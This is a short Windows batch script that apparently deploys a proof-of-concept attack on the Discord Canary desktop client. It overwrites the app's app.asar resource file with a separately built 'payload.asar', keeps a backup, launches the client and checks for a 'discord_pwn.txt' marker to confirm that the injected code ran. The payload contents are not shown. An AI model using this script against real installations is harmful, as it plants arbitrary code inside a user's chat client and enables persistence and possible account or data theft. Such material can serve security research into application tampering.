@echo off
setlocal

set ASAR=%~dp0payload.asar
set TARGET=%LOCALAPPDATA%\DiscordCanary\app-1.0.1424\resources\app.asar
set MARKER=%TEMP%\discord_pwn.txt

if not exist "%ASAR%" (
    echo [-] payload.asar not found. Run: python build_payload.py
    exit /b 1
)

if exist "%TARGET%" (
    copy /y "%TARGET%" "%TARGET%.bak" >nul
    echo [+] backup: %TARGET%.bak
)

copy /y "%ASAR%" "%TARGET%" >nul
echo [+] deployed to %TARGET%

start "" "%LOCALAPPDATA%\DiscordCanary\app-1.0.1424\DiscordCanary.exe"
echo [*] waiting...
timeout /t 8 /nobreak >nul

if exist "%MARKER%" (
    echo [+] CONFIRMED
    type "%MARKER%"
) else (
    echo [-] marker not found
)
